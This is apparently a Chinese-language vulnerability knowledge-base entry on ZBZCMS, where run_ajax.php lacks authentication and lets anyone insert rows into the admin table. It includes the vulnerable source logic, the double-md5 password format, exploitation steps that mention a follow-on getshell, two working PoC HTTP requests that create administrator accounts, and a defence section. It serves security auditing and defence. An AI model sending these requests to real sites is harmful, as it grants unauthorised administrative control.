---
id: web-generic-auth-zbzcms-run-ajax-insert-admin-account
title: ZBZCMS run_ajax.php 未授权任意表插入：run=add 直插 admin 表或 run=admin 自动哈希口令，凭空创建管理员账号
type: scenario
domain: web
path: web/generic/auth
technique: zbzcms-run-ajax-unauth-insert-admin
aliases:
- ZBZCMS 任意管理员添加
- 某CMS 任意管理员添加
- run_ajax insert 任意表
- table=admin 插入管理员
- 未授权添加管理员
tags:
- php
- cms
- zbzcms
- auth-bypass
- mass-assignment
- sql-insert
- admin-account
- unauth
- source-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T02:11:08+08:00'
  notes: 已对照原文与26张图核对：run=add 的 insert($_GET[table],$_POST) 与 run=admin 的 jiami(login_input(mima))+time()+insert(admin) 源码（图01/05）一致，图03/04/06/07 证明 test/test2 入库。核对时修正：fb469d7ef430b0baf0cab6c436e70375 实为 md5(md5(test))（jiami 双重 md5，库中 admin=c3284d0f94606de1fd2af172aba15bf3 亦为 md5(md5(admin))），非普通 md5；PoC 方法改为原文实际的 POST。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

ZBZCMS 的 `cms/cms/admin/run_ajax.php` 没有任何鉴权，`run=add` 分支直接执行 `$c_sql->insert($_GET['table'], $_POST)`，表名取自 GET、字段与值全部来自 POST；攻击者把 table 设为 `admin`、按 admin 表结构提交 `guanliyuan/mima/dengji/chuangjianshijian` 即可插入一条管理员记录（`mima` 需为后台 `jiami()` 的双重 md5 格式），另一分支 `run=admin` 会自动对 mima 做 `jiami(login_input())` 并补 `time()` 后插入 admin 表，同样可凭空创建可登录后台的管理员。

## 原理

- **无鉴权的 ajax 控制器**：`run_ajax.php` 位于 admin 目录，但文件本身没有引入登录校验（原文 0x2 明确「未做任何鉴权」），直接按 `$_GET['run']` 分派业务函数，外部访问即可执行。
- **任意表插入**：`if($run=='add'){ echo $c_sql->insert($_GET['table'],$_POST); }`。`insert()` 把第二个参数（整个 `$_POST`）当作字段=>值集合拼进 `INSERT INTO <table>`，表名与字段均无白名单/转义校验。admin 表结构为 `id/guanliyuan/mima/dengji/chuangjianshijian`（id 自增），因此构造同名 POST 字段即可控制插入内容。
- **口令格式**：登录校验按 admin.mima 的哈希比对，ZBZCMS 的 `jiami()` 为双重 md5：`md5(md5('test')) = fb469d7ef430b0baf0cab6c436e70375`（库中 admin 的默认口令 `admin` 对应 `md5(md5('admin')) = c3284d0f94606de1fd2af172aba15bf3`），文章最终以该双重 md5 值插入 test 成功；`dengji=1` 为管理员等级。插入后即可用该账号登录后台。
- **run=admin 变体**：`$_POST['mima']=jiami(login_input($_POST['mima'])); $_POST['guanliyuan']=login_input($_POST['guanliyuan']); $_POST['chuangjianshijian']=time(); echo $c_sql->insert('admin',$_POST);`。攻击者只需提交明文 `mima` 与 `guanliyuan`，服务端自动哈希、补时间并插入 admin 表（文章提交 `mima=test2&guanliyuan=test2&dengji=1` 成功）。
- **为什么成立**：把「执行任意 SQL/写任意表」的能力暴露成 HTTP 参数，是最典型的 mass assignment/任意数据写入；鉴权缺失又把利用面放到未授权。

## 触发条件

- 目标为 ZBZCMS（原文环境 PHP 7.3.4 + phpstudy）；
- `/cms/cms/admin/run_ajax.php` 可直接访问且未做会话/权限校验；
- 数据库账号对 admin 表有 INSERT 权限（应用自身连接通常具备）；
- 已知 admin 表字段名（可从源码/默认结构获得）。

## 利用步骤

1. 直接访问 `run_ajax.php?run=add&table=admin`，POST 构造管理员字段；`mima` 使用目标登录逻辑对应的哈希（如 `md5(md5(...))`，与后台 `jiami()` 一致）。
2. 或访问 `run_ajax.php?run=admin`，POST 明文 `mima/guanliyuan/dengji`，由服务端自动哈希并插入。
3. 查看响应/数据库确认新记录（文章截图 id=2 test、id=5 test2）。
4. 用新账号登录后台，获得管理员权限；后续可结合后台文件写入/上传 getshell。

## PoC

```http
POST /cms/cms/admin/run_ajax.php?run=add&table=admin HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

guanliyuan=test&mima=fb469d7ef430b0baf0cab6c436e70375&dengji=1&chuangjianshijian=1
```

```http
POST /cms/cms/admin/run_ajax.php?run=admin HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

mima=test2&guanliyuan=test2&dengji=1
```

（`fb469d7ef430b0baf0cab6c436e70375` 为 `test` 的双重 md5 `md5(md5('test'))`，即 ZBZCMS `jiami()` 的存储格式；`run=admin` 分支会自动完成该变换，`run=add` 则需手工按此格式提交。）

## 变体与关联

- **同文件任意文件写入**：`run=wenjian_edit` 可直接写任意路径 PHP（见 [[web-php-rce-zbzcms-run-ajax-wenjian-edit-file-write]]），可绕过登录直接 getshell；两个漏洞共同说明该 ajax 控制器完全未鉴权。
- **任意表写入的通用形态**：表名/字段来自请求的 CRUD 接口都存在同类风险，审计时关注 `insert($_GET['table'], $_POST)` 一类模式。

## 检测与防御

- 所有 admin/ajax 入口统一引入登录与权限校验，禁止仅靠目录路径做访问控制；
- 表名、字段名使用白名单/固定映射，不接受请求直接指定；写入前按业务字段过滤 `$_POST`（只允许白名单字段）；
- 口令哈希使用强算法（password_hash），不使用裸 md5；数据库账号最小权限；
- 日志与 WAF 检测对 `table=admin`、未认证访问 admin/run_ajax.php 的请求。
